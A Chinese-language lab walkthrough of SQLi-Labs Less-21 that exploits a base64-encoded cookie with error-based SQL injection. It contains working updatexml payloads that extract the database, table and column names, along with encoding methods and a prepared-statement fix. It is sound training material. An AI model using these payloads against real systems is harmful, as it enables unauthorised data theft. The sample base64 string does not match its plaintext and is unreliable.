# SQLi-Labs Less-21 Cookie Base64 注入 通关笔记

> L20 的 Cookie 是明文，L21 把它 **base64 编码**了。
>
> 但 base64 不是加密——**解出来还是原文。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-21 (Cookie Injection - Base64 encoded - Error Based) |
| 地址 | `http://localhost/sqli-labs/Less-21/` |
| 注入点 | Cookie 的 `uname`（**base64 编码**） |
| 方法 | 报错注入 |

---

## 二、后台代码

### 2.1 登录时写入 Cookie

```php
setcookie('uname', base64_encode($row1['username']), time()+3600);
```

**Cookie 里的值变成：**

```
uname=YWRtaW4=          ← "admin" 的 base64
```

### 2.2 读取时解码（注入点）

```php
$cookee = base64_decode($cookee);                  // 先解码
$sql = "SELECT * FROM users WHERE username=('$cookee') LIMIT 0,1";
$result = mysqli_query($con1, $sql);
if(!$result){
    die('Issue with your mysql: ' . mysqli_error($con1));
}
```

**解码后的内容被拼进 SQL。**

**闭合符 = `')`**（单引号 + 括号）

---

## 三、我的解题步骤

### 步骤 1：登录拿到 Cookie

**`admin` / `admin` 登录，Cookie 变成：**

```
uname=YWRtaW4=
```

### 步骤 2：构造 payload 并 base64 编码

**明文 payload：**

```
1') and updatexml(1,concat(0x7e,database()),1) #
```

**base64 编码后：**

```
MScpIGFuZCB1cGRhdGV4bWwoMSxjb25jYXQoMHg3ZSxkYXRhYmFzZSgpLDAeN2UpLDEpICM=
```

> 实际编码请自己算，不同工具结果一致。

**把 Cookie 改成：**

```
uname=<base64 结果>
```

**实测返回：**

```
Issue with your mysql: XPATH syntax error: '~security~'
```

### 步骤 3：为什么用 `#`

**Header 会吃掉结尾空格，`-- ` 不管用（L20 踩过）。**

**`#` 不需要空格。**

### 步骤 4：爆表名

**明文：**

```
1') and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) #
```

**base64 后放进 Cookie。**

**实测：**

```
'~emails,referers,uagents,users~'
```

### 步骤 5：爆字段

**明文：**

```
1') and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) #
```

**实测：**

```
'~id,username,password~'
```

---

## 四、原理分析

### 4.1 base64 不是安全措施

| | base64 | 加密 |
| --- | --- | --- |
| 可逆吗 | ✅ 谁都能解 | 需要密钥 |
| 防篡改吗 | ❌ | ✅ |
| 用途 | 编码传输 | 保护内容 |

**base64 只是"换一种写法"，安全性为零。**

### 4.2 流程

```
你写的 Cookie（base64）
        ↓
base64_decode()
        ↓
明文 payload
        ↓
拼进 SQL
```

**所以注入方式和 L20 一样，只是多一步编码。**

### 4.3 为什么要编码

**因为 Cookie 里不能放太多特殊字符（分号、逗号、空格）。**

**base64 之后只剩 `A-Za-z0-9+/=`，安全多了。**

**但这也顺便"骗"了一些人——看起来像密文，其实是明文。**

---

## 五、怎么编码

### 方式一：浏览器 Console

```js
// 编码
btoa("1') and updatexml(1,concat(0x7e,database()),1) #")

// 解码
atob("...")
```

> 注意：`btoa` 只支持 ASCII，中文要先处理。

### 方式二：Python

```python
import base64
payload = "1') and updatexml(1,concat(0x7e,database()),1) #"
print(base64.b64encode(payload.encode()).decode())
```

### 方式三：Burp Decoder

**粘贴 → Encode as → Base64。**

### 方式四：在线工具

**搜"base64 编码"。**

---

## 六、L20 / L21 对比

| | L20 | **L21** |
| --- | --- | --- |
| Cookie 格式 | 明文 | **base64** |
| 闭合 | `'` | **`')`** |
| 解码 | 无 | `base64_decode()` |
| 注释符 | `#` | `#` |
| 方法 | 报错注入 | 报错注入 |

**只多了"编码/闭合括号"两点。**

---

## 七、踩坑

### 坑 1：忘了 base64 编码

**直接放明文 → `base64_decode` 解出乱码 → 注入失败。**

### 坑 2：用了 `-- `

**Header 吃结尾空格，注释失效。用 `#`。**

### 坑 3：闭合只写 `'`

**L21 有括号，要 `')`。**

### 坑 4：base64 里有 `+` 被当成空格

**URL 编码时 `+` 要写成 `%2B`。**

**在 Cookie 头里一般没问题，但用 URL 传时要小心。**

---

## 八、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? LIMIT 0,1");
$stmt->bind_param('s', $cookee);
$stmt->execute();
```

**外加：不要用 Cookie 存可注入的内容，用随机的 session id。**

**base64 不算"保护"，别拿它当安全措施。**

---

## 九、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | Cookie `uname`（base64） |
| 闭合 | `')` |
| 注释 | `#` |
| 流程 | 明文 payload → base64 → 塞 Cookie |

**一句话**：

> **base64 只是"换个写法"，解出来还是你的原文。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MDN: base64](https://developer.mozilla.org/zh-CN/docs/Glossary/Base64)
